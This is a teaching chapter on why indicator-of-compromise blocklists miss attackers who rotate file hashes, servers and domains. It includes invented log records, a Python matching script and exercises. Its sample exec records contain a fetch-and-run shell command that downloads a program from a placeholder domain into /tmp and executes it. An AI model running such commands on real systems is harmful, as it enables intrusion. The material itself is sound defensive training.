## Why Yesterday's Blocklist Misses Today

### Advance Organizer

In Chapter 4 you started from an anchor event and built a timeline of one intrusion. This chapter turns what you learned into checks that run as programs against every new event.

The simplest check is a list of bad values. This unit answers one question: **if the attacker changes something small, which of your matches disappear?** Writing better checks and planning a full response come later.

Three ideas you will reuse:

- A process reports its own `comm` and `argv`, so it can lie in them, while a file hash identifies the exact bytes of a file.
- A flow record shows who talked to whom, when, and how many bytes went each way, but not the content.
- A timeline grows from an anchor event by following shared keys backward and forward.

> [!question] Entry Prediction  
> Yesterday's intrusion gave you a program's hash, a server's IP address, and a domain name. Today the attacker adds one byte to the program, moves to a new server, and uses a new domain. The steps are otherwise identical.
>
> 1. How many of your three values will match today?
> 2. Does adding 100,000 other known-bad values change your answer?
>
> Write down both answers before reading on.

> [!check]- Answer & Why
>
> 1. **None.** Each of the three values was replaced.
> 2. **No**, unless those 100,000 entries already contain today's new values. A list can only match what was written into it.

---

### Intuition to Formalism

#### Start with one byte

A **hash** is a fixed-length fingerprint computed from a file's bytes. You can reproduce this in a terminal. The second input has one extra byte, a newline (`\n`).

```text
$ printf 'hello' | sha256sum
2cf24dba5fb0a30e26e83b2ac5b9e29e1b161e5c1fa7425e73043362938b9824  -
$ printf 'hello\n' | sha256sum
5891b5b522d5df086d0ff0b110fbd9d21bb4fc7163af34d08286a2e846f6be03  -
```

The two results share no useful resemblance. A typical Linux program still runs with a byte added to its end, so an attacker can get a new hash without changing what the program does.

#### Yesterday: the intrusion

These are simplified records from a Linux sensor, a DNS resolver, a flow sensor, and a cloud audit log. Hashes and key IDs are shortened for display, and all names and addresses are invented.

```json
{"ts":"2026-12-24T02:14:07Z","log":"exec","host":"web-02","pid":4410,"ppid":902,"parent_exe":"/usr/sbin/php-fpm8.2","exe":"/usr/bin/dash","argv":"sh -c 'curl -so /tmp/.u https://cdn.updates-mirror.example/a && chmod +x /tmp/.u && /tmp/.u'"}
{"ts":"2026-12-24T02:14:08Z","log":"dns","host":"web-02","query":"cdn.updates-mirror.example","answer":"203.0.113.45"}
{"ts":"2026-12-24T02:14:11Z","log":"exec","host":"web-02","pid":4415,"ppid":4410,"exe":"/tmp/.u","sha256":"7d1e…c4"}
{"ts":"2026-12-24T02:14:12Z","log":"flow","host":"web-02","pid":4415,"dst_ip":"203.0.113.45","dst_port":443,"sni":"cdn.updates-mirror.example"}
{"ts":"2026-12-24T02:19:40Z","log":"cloud","eventName":"AssumeRole","src_ip":"203.0.113.45","caller":"assumed-role/web-role/i-0a1b2c","roleArn":"arn:aws:iam::111122223333:role/backup-reader","issuedKeyId":"ASIA…Q7"}
```

Read them as one story. The web application process starts a shell, the shell downloads a program and runs it, the program connects out, and the web server's cloud role is then used from the same outside address to get a second role. Here `i-0a1b2c` is web-02's instance ID.

#### Turning the story into a list

An **indicator of compromise** (IOC) is a specific observed value that suggests a known intrusion if you see it again: a file hash, an IP address, a domain name.

**Blocklist matching** means checking whether a named field in an event is exactly equal to any value on a list of indicators.

```python
import json

# Exact values taken from yesterday's intrusion.
blocklist = {
    "sha256": {"7d1e…c4"},
    "dst_ip": {"203.0.113.45"},                # where our hosts connect to
    "src_ip": {"203.0.113.45"},                # where cloud calls come from
    "query":  {"cdn.updates-mirror.example"},  # DNS lookups
    "sni":    {"cdn.updates-mirror.example"},  # server name in the TLS handshake
}

for line in open("events.jsonl"):              # one event per line
    event = json.loads(line)                   # JSON text becomes a dictionary
    for field, bad_values in blocklist.items():
        if event.get(field) in bad_values:     # exact equality only
            print(event["ts"], event.get("host", "cloud"), field, event[field])
```

On yesterday's records this prints **five matches**: `query`, `sha256`, `dst_ip`, `sni`, and `src_ip`. The first record, where the web process starts a shell, matches nothing.

#### Today: the same steps

```json
{"ts":"2026-12-25T03:41:02Z","log":"exec","host":"web-03","pid":7120,"ppid":881,"parent_exe":"/usr/sbin/php-fpm8.2","exe":"/usr/bin/dash","argv":"sh -c 'curl -so /tmp/.c https://static.assets-sync.example/b && chmod +x /tmp/.c && /tmp/.c'"}
{"ts":"2026-12-25T03:41:03Z","log":"dns","host":"web-03","query":"static.assets-sync.example","answer":"198.51.100.77"}
{"ts":"2026-12-25T03:41:06Z","log":"exec","host":"web-03","pid":7125,"ppid":7120,"exe":"/tmp/.c","sha256":"b83a…19"}
{"ts":"2026-12-25T03:41:07Z","log":"flow","host":"web-03","pid":7125,"dst_ip":"198.51.100.77","dst_port":443,"sni":"static.assets-sync.example"}
{"ts":"2026-12-25T03:46:30Z","log":"cloud","eventName":"AssumeRole","src_ip":"198.51.100.77","caller":"assumed-role/web-role/i-0d4e5f","roleArn":"arn:aws:iam::111122223333:role/backup-reader","issuedKeyId":"ASIA…M2"}
```

The program prints **nothing**.

**Indicator rotation** is the attacker replacing a value you could match on (rebuilding a file, moving servers, switching domains) while carrying on the same activity.

```mermaid
flowchart TB
    A["Web process starts a shell"] --> B["Shell looks up a domain and downloads"]
    B --> C["Downloaded program runs"]
    C --> D["Program connects out"]
    D --> E["Web role used from outside"]
    B -.- B1["query<br/>yesterday: cdn.updates-mirror<br/>today: static.assets-sync"]
    C -.- C1["sha256<br/>yesterday: 7d1e…c4<br/>today: b83a…19"]
    D -.- D1["dst_ip and sni<br/>both replaced today"]
    E -.- E1["src_ip<br/>yesterday: 203.0.113.45<br/>today: 198.51.100.77"]
```

The solid arrows are what the attacker **did**, and they are the same on both days. The dotted boxes are what the list **read**, and all of them changed.

#### Worked example: change only one byte

Suppose the attacker adds one byte to the program and changes nothing else.

| Step | Question | Result | Why |
| --- | --- | --- | --- |
| 1 | Does `sha256` still match? | **No** | The hash is computed from the file's bytes, and they changed. |
| 2 | Does `query` still match? | Yes | The same domain is looked up. |
| 3 | Do `dst_ip` and `sni` still match? | Yes | The program connects to the same server by the same name. |
| 4 | Does `src_ip` still match? | Yes | The cloud call comes from the same machine. |

One match disappears and four remain. The method: **for each list entry, ask whether the thing that value comes from was changed.**

#### Faded example: change only the server

The attacker keeps the program and the domain, but points the domain at `198.51.100.77` and makes cloud calls from that new server.

> [!question] Finish the analysis
>
> - `sha256` still matches, because the file is unchanged.
> - `query` still matches, because the same name is looked up.
> - What happens to `dst_ip`, `sni`, and `src_ip`? How many of the five matches remain?

> [!check]- Answer & Why
>
> - `dst_ip` **is lost**, because the connection goes to a new address.
> - `sni` **stays**, because the program still asks for the server by the same name.
> - `src_ip` **is lost**, because the cloud calls come from the new machine.
>
> **Three of five remain.** The DNS record's `answer` field now shows the new address, but the list never held the new value.

#### The general rule

For a field $f$ with a list of bad values $L_f$:

$$
\text{match} \iff \text{event}[f] \in L_f
$$

In words, a match happens exactly when the event's value is on the list. If the attacker replaces a value with one that is not on the list, that match disappears. Matches on unchanged values survive.

---

### First-Principles Mechanism & Misconceptions

#### Why rotation works

- **Hashes have no "almost".** A cryptographic hash is designed so that changed input gives an unrelated-looking result. You cannot ask whether two hashes are close.
- **Addresses and names are replaceable.** The attack needs *some* server that answers, not one particular server.
- **A list records the past.** A value gets onto it only after someone has seen it and reported it.

#### Where blocklists still help

A blocklist is limited, not useless.

- **Reuse:** attackers do not always rotate, and a match on a reused value is a quick, clear lead.
- **Looking backward:** a newly learned indicator can be searched across stored logs to find other affected hosts and widen your view of the blast radius. A live matching loop only checks events as they arrive, so this is a separate search.
- **Strength differs:** a SHA-256 match is strong evidence of the identical file. An IP match is weaker, because one address can serve many customers or be reassigned later.

#### Misconception 1: "A big enough list is durable detection"

> [!question] Predict  
> Your list grows from 3 entries to 1,000,000 hashes and IPs. An attacker rebuilds their program this morning, producing a file nobody has seen. What is the chance your hash entries match it?

> [!check]- Answer & Why  
> **Effectively zero.** The new hash did not exist when the entries were collected.
>
> **Refute:** size adds more *previously seen* values. It does not add values created afterward.
>
> **Repair:** treat the list as memory of known things. No match means "nothing on the list was seen", not "no intrusion". Also look at what happened. Both days show an anomalous parent-child lineage (a web process starting a shell) that the list never examined. That is a useful lead, though not proof by itself.

Old entries can also cause harm. Say an IP address was bad months ago and now belongs to a legitimate service. In a practice week it causes 40 matches, of which 2 are real. Precision is $2/40 = 5\%$, so 19 of every 20 matches waste an investigator's time.

#### Misconception 2: "Collect more logs and the list will catch it"

> [!question] Predict  
> You add a web proxy log that records today's domain in a field called `server_name`. You add today's domain to the list under `sni`. Does the program report the proxy events?

> [!check]- Answer & Why  
> **No.** `event.get("sni")` finds no such field in a proxy record, so nothing matches and no error appears.
>
> **Refute:** more records add volume, not necessarily matches.
>
> **Repair:** map each new source into your common event schema (here, rename `server_name` to `sni`), then test with a record you know should match. To judge whether a value is *unusual*, you also need to know what is normal, such as how many hosts usually contact that destination.

#### Misconception 3: "On a match, shut the host down first"

**Containment** means stopping the attacker from doing more.

> [!question] Predict  
> Yesterday's hash matches on web-02 at 02:14. It is now 02:25 and you power the host off. Is the attacker contained?

> [!check]- Answer & Why  
> **Not necessarily.** At 02:19 the outside machine used the web role to obtain a second, temporary credential for `backup-reader`. Powering off web-02 does not cancel it. It can keep working until it expires or its access is denied.
>
> Powering off also destroys live evidence, such as what is in memory and which connections are open.
>
> **Repair:** treat a match as an anchor event. Trace forward to find what the attacker now holds, then choose actions that cover all of it. Urgent harm can still justify fast isolation, but one host is not automatically the whole intrusion.

---

### Contrasting Cases

Each case starts from yesterday's intrusion and changes one thing.

|  | Case A: new domain, same server | Case B: cloud calls from another machine | Non-example: file renamed |
| --- | --- | --- | --- |
| Change | New name points to `203.0.113.45` | Host activity unchanged; API calls come from a new address | `/tmp/.u` becomes `/tmp/.helper`, same bytes |
| Matches lost | `query`, `sni` | `src_ip` | None |
| Matches left | 3 of 5 | 4 of 5 | 5 of 5 |
| Rotation of a listed value? | Yes | Yes | **No** |

Case B shows that one address appearing in two logs gives two separate matches, which can be lost separately. The rename looks like evasion, but the list never read the file's path, and a hash covers contents, not the name.

---

### Exit Check

Answer each from memory before opening it.

> [!question] 1. Mechanism recall  
> Why does adding one byte to the program remove the hash match but leave the flow record's IP match in place?

> [!check]- Answer & Why  
> The hash is computed from the file's bytes, so changed bytes give a new value. The destination IP comes from where the program connects, which the added byte did not alter. Each match depends only on its own field.

> [!question] 2. Discrimination  
> Which of these can remove a match from a list of hashes and IPs?  
> (a) Renaming the program file  
> (b) Rebuilding the program with one text string changed  
> (c) Restarting the same program, giving it a new PID  
> (d) Moving the server to a new IP while keeping its domain

> [!check]- Answer & Why  
> **(b) and (d).** (b) changes the file's bytes and so its hash. (d) changes the address. (a) leaves the contents alone, and (c) changes a value the list never held.

> [!question] 3. Novel transfer  
> In a DNS tunneling case, data is encoded into subdomain names. Your list holds all 500 full query names seen yesterday, such as `4a6f686e.t.badzone.example`. Today the same tool sends different data through the same parent domain. How many of today's queries match on the full name? What could still match?

> [!check]- Answer & Why  
> Expect **none**. Different data produces different labels, so each full name is new. The values rotate without the attacker doing anything extra.
>
> A check that extracts the parent domain `badzone.example` and compares that would still match. It stops matching once the attacker moves to another parent domain.

> [!question] 4. Spiral link: names and flows  
> On another host, the list is silent. A process has `comm` = `kworkerd` and `exe` = `/tmp/.q`. Its flow to an address you have not seen before shows 48 MB uploaded and 90 KB downloaded. What can you conclude?

> [!check]- Answer & Why
>
> - `comm` is self-reported, so `kworkerd` does not show that this is a kernel worker.
> - A program running from `/tmp` is worth investigating.
> - The upload is about $48{,}000 / 90 \approx 533$ times the download, which suggests data may be leaving. A flow record cannot show the content.
>
> These are **leads, not proof**. A legitimate backup also uploads far more than it downloads, so test that competing explanation. The list's silence counts for neither side.

---

### Retention Anchors

**Primitives**

- **Indicator of compromise:** a specific value seen in a known intrusion.
- **Blocklist matching:** exact equality between an event field and a listed value.
- **Indicator rotation:** the value changes while the activity continues.

**Causal edges**

- Changed file bytes → new hash → hash match lost.
- New server → new address → IP matches lost.
- New domain → DNS and SNI matches lost.
- Unchanged source of a value → that match survives.

**Refuted**

- "A bigger list is durable." It still holds only values already seen.
- "More logs fix it." A record matches only if its field is mapped and its value is listed.
- "Kill the host first and you are done." Credentials already issued can outlive the host.

**One question to carry forward:** *If the attacker changes this one thing, which of my matches disappear?*
